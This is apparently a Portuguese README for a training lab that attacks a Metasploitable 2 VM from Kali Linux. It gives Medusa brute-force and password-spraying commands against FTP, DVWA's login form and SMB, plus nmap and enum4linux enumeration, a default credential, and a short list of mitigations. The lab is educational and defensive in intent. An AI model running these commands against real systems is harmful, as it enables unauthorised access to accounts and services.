Laboratório de Força Bruta com Medusa — Kali Linux + Metasploitable 2

Auditoria ofensiva controlada em FTP, Web (DVWA) e SMB

Visão Geral

Este projeto documenta testes práticos de força bruta utilizando o Kali Linux e a ferramenta Medusa. Utilizamos o Metasploitable 2 como ambiente vulnerável para simular cenários reais de auditoria ofensiva.

O objetivo é demonstrar como ataques de autenticação funcionam na prática, como automatizá-los e como mitigá-los.

Arquitetura do Laboratório
VirtualBox
│
├── Kali Linux (atacante) – 192.168.56.10
└── Metasploitable 2 (alvo) – 192.168.56.20


Ambas as VMs configuradas em rede Host-Only.

Ferramentas Utilizadas

Medusa — ataque de força bruta modular (FTP, SMB, HTTP)

Nmap — enumeração de portas/serviços

Enum4Linux — enumeração SMB

Python — automação de ataques Web (DVWA)

Wordlists personalizadas

Cenário 1 — Ataque FTP com Medusa
1.1 Enumeração
nmap -sV -sC 192.168.56.20


Resultado esperado:

21/tcp open ftp vsftpd 2.3.4

1.2 Wordlist

Arquivo: wordlists/ftp.txt

admin
password
msfadmin
123456
ftp

1.3 Ataque FTP
medusa -h 192.168.56.20 -u msfadmin -P wordlists/ftp.txt -M ftp


Credenciais encontradas:

msfadmin : msfadmin

Cenário 2 — Brute Force Web (DVWA)
2.1 Acessar DVWA
http://192.168.56.20/dvwa


Define:

Security Level: Low

2.2 Ataque com script Python (incluído mais abaixo)

Automação com sessão + tokens
Bypass do formulário
Teste de wordlist

Cenário 3 — Password Spraying em SMB
3.1 Enumeração de usuários
enum4linux -a 192.168.56.20


Exemplo de usuários encontrados:

msfadmin
user
service


Coloque em: wordlists/users.txt

3.2 Password Spraying
medusa -h 192.168.56.20 -U wordlists/users.txt -p 123456 -M smbnt


Ataque rápido sem travar contas.

Mitigações Recomendadas

MFA obrigatório

Rate limiting / fail2ban

Bloqueio após tentativas consecutivas

Desabilitar serviços inseguros (FTP, Telnet)

Monitoramento de logs (Wazuh, OSSEC, Sysmon)

Estrutura Recomendada do Repositório
/medusa-project
│
├── README.md
│
├── scripts
│   ├── dvwa_bruteforce.py
│   └── smb_spray.sh
│
└── wordlists
    ├── ftp.txt
    ├── dvwa.txt
    └── users.txt

Enumeração avançada
nmap -p- -T4 -A -v 192.168.56.20 -oN fullscan.txt

FTP brute force com threads
medusa -h 192.168.56.20 -U users.txt -P rockyou.txt -M ftp -t 8 -f

Ataque SMB com wordlist pesada
medusa -h 192.168.56.20 -U users.txt -P passwords.txt -M smbnt -t 10 -O smb-results.txt

Ataque HTTP Form com detecção de falha
medusa -h 192.168.56.20 \
       -u admin \
       -P dvwa.txt \
       -M http \
       -m FORM:"/dvwa/login.php?username=&password=&Login=Login" \
       -m ERROR:"Login failed"